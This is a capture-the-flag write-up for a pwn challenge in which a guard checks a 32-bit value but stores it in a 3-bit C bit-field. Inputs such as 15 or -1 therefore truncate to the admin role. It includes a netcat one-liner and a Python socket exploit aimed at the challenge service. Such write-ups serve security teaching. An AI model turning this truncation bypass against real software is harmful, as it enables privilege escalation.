# Three Bit Role — Solution

**Category:** Pwn | **Points:** 250 | **Type:** DynamicContainer (isolated TCP service, `fixture.c` provided)

## Flag

Not recorded in our notes. The flag is per-team and dynamic, so run the exploit below against your live instance to get it. The README gives the format as `PCC{64 uppercase hex}`. Our other solved fixtures returned flags with a `TAS{…}` prefix.

---

## Vulnerability / Concept

**Bit-field truncation (implicit integer narrowing).**

The role is stored in a C bit-field that is only **3 bits wide** (`unsigned int role:3`), so it can only hold 0–7. The program refuses the request if the number you send is exactly `7` (admin), but it does this check on the **full 32-bit value** before storing it in the 3-bit field. When a larger unsigned value is assigned to an unsigned bit-field, C keeps only the low 3 bits (`value mod 8`). Any number whose low 3 bits are `111` gets past the check, but it is stored as `7`.

### Vulnerable code (from `fixture.c`, reformatted)

```c
struct { unsigned int role:3; } s;                          // only 3 bits: 0..7
unsigned int requested = (unsigned int)strtoul(line, NULL, 10);
if (requested == 7) return 0;      // guard checks the FULL 32-bit value
s.role = requested;                // silently truncated: role = requested & 0b111
if (s.role == 7) win();            // win() -> puts(flag)
```

The service wrapper sends the flag to the process as the first stdin line (`fgets(flag, …)`). The first line you see is the banner `Send one request line`.

---

## Step-by-step Procedure

1. **Read the source.** In `main`, the decimal number you send becomes `requested`. Values equal to 7 are rejected, and everything else is stored in the 3-bit field `s.role`.
2. **Notice the type mismatch.** The guard compares a 32-bit `unsigned int`, but the field it protects is 3 bits wide. Assigning to the field keeps `requested & 7`.
3. **Pick a number that ends in binary `111` but is not 7.** The smallest one is `15` (`0b1111`):
   - `requested = 15` → `15 != 7` → the guard passes.
   - `s.role = 15 & 7 = 7` → `s.role == 7` → `win()`.
4. **Connect to the service** and read the banner line `Send one request line`.
5. **Send `15` followed by a newline.**
6. **Read the reply.** It is the flag.

---

## Key Insight

> The check runs on the **wide** value and the decision runs on the **narrow** value.
> `15`, `23`, `31`, … (`8k + 7`, k ≥ 1) all become `7` once they are squeezed into 3 bits.

Other inputs that work: `23`, `31`, `39`, `4294967295`, or even `-1`. `strtoul("-1")` returns `ULONG_MAX`, which becomes `0xFFFFFFFF` (≠ 7) and then `0b111` = 7 in the field.

---

## Payload / Commands

### Exact payload

```
15
```

(ASCII `31 35 0a`: the decimal text `15` and a newline.)

### Netcat one-liner

```bash
printf '15\n' | nc HOST PORT
```

### Python exploit (same as `exploit.py`)

```python
#!/usr/bin/env python3
import socket, sys

HOST = sys.argv[1] if len(sys.argv) > 1 else "localhost"
PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 1337

s = socket.create_connection((HOST, PORT))
print("[*] Banner:", s.recv(1024).decode().strip())   # "Send one request line"
s.sendall(b"15\n")                                     # 15 & 7 == 7, but 15 != 7
print("[+] Flag:", s.recv(1024).decode().strip())
s.close()
```

Run: `python3 exploit.py HOST PORT`

---

## Verification

1. **Local test** (Linux/WSL). The fixture expects the flag as its first stdin line:
   ```bash
   gcc -w -o tbr fixture.c
   printf 'PCC{TEST}\n15\n' | ./tbr     # -> Send one request line / PCC{TEST}
   printf 'PCC{TEST}\n7\n'  | ./tbr     # -> only the banner (guard blocks literal 7)
   ```
   We ran both commands. `15` printed the test flag and `7` printed nothing after the banner.
2. **Live:** the reply line after the banner is the flag, `<PREFIX>{` + 64 uppercase hex characters + `}`. An empty reply means the value did not reduce to 7 (or was exactly 7).
3. Submit the flag on the platform. A correct flag is accepted at once.
